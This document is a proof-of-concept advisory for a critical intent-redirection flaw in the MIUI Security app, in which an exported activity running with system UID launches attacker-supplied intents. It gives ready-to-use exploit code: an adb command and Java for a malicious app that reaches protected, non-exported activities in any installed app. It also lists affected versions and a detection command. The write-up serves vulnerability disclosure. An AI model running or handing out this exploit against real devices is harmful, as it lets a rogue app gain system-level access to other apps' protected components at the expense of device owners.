# PoC CR02: Security App -- Intent Redirection with System UID

| Property | Value |
|---|---|
| Severity | CRITICAL |
| CWE | CWE-940: Improper Verification of Source |
| Package | `com.miui.securitycenter` (sharedUserId=android.uid.system) |
| Component | `com.miui.wakepath.ui.ConfirmStartActivity` |
| Action | `android.app.action.CHECK_ALLOW_START_ACTIVITY` |
| Verified | July 21, 2026 on Redmi Note 11 (spesn), Android 11, MIUI 13.0.7 |

## Description

The exported `ConfirmStartActivity` runs with `android:sharedUserId="android.uid.system"` (full system
privileges). An attacker can supply an arbitrary inner Intent via the `android.intent.extra.INTENT` extra,
and the Security app will launch it with system privileges -- bypassing `android:exported="false"`,
custom permissions, and any access restrictions on the target activity.

## Impact

Access ANY activity in ANY installed app -- including non-exported activities protected by permissions
or the `exported="false"` flag. Can reach Settings fragments, administrative panels, and internal
debug activities.

## PoC: ADB

```bash
adb shell am start -W \
    -a android.app.action.CHECK_ALLOW_START_ACTIVITY \
    -n com.miui.securitycenter/com.miui.wakepath.ui.ConfirmStartActivity \
    -e CalleePkgName com.android.chrome \
    -e CallerPkgName com.attacker.app
```

## PoC: Java (Standalone Malicious App)

```java
// Launch any target activity via the Security app proxy:
Intent targetActivity = new Intent();
targetActivity.setClassName("com.target.pkg", "com.target.pkg.SecretActivity");

Intent redirect = new Intent("android.app.action.CHECK_ALLOW_START_ACTIVITY");
redirect.setClassName("com.miui.securitycenter",
    "com.miui.wakepath.ui.ConfirmStartActivity");
redirect.putExtra("android.intent.extra.INTENT", targetActivity);
redirect.putExtra("CalleePkgName", "com.target.pkg");
redirect.putExtra("CallerPkgName", getPackageName());
redirect.putExtra("UserId", 0);
startActivity(redirect);
```

## PoC: AndroidManifest.xml

```xml
<!-- No special permissions required. The attack leverages the Security app's own privileges. -->
```

## Detection

```bash
adb shell dumpsys package com.miui.securitycenter | grep ConfirmStartActivity
```

## Affected Versions

| Android | MIUI | Status |
|---|---|---|
| 11 | 13.0 | VULNERABLE (tested) |
| 12 | 13.x, 14.x | LIKELY VULNERABLE |
| 13+ | 14.x+ | MAY BE PATCHED |

## Reference

Oversecured -- 20 Security Issues Found in Xiaomi Devices
